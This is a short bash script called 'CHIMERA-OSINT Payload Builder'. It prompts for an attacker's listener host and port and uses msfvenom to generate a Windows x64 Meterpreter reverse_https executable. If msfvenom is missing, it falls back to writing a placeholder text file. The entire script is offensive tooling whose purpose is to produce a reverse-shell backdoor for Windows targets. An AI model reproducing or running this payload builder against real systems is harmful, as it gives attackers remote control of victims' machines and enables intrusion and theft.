#!/bin/bash
# CHIMERA-OSINT Payload Builder

echo "Payload Builder - Windows example:"
read -p "Enter LHOST: " lhost
read -p "Enter LPORT [443]: " lport
lport=${lport:-443}

if command -v msfvenom >/dev/null 2>&1; then
    output="/opt/chimera-osint/payloads/chimera-$(date +%s).exe"
    msfvenom -p windows/x64/meterpreter/reverse_https LHOST=$lhost LPORT=$lport -f exe -o "$output"
    echo "Payload created: $output"
else
    echo "msfvenom not found. Creating test payload..."
    mkdir -p /opt/chimera-osint/payloads
    echo "Test payload - $(date)" > "/opt/chimera-osint/payloads/test-$(date +%s).txt"
fi

read -p "Press Enter to continue..."
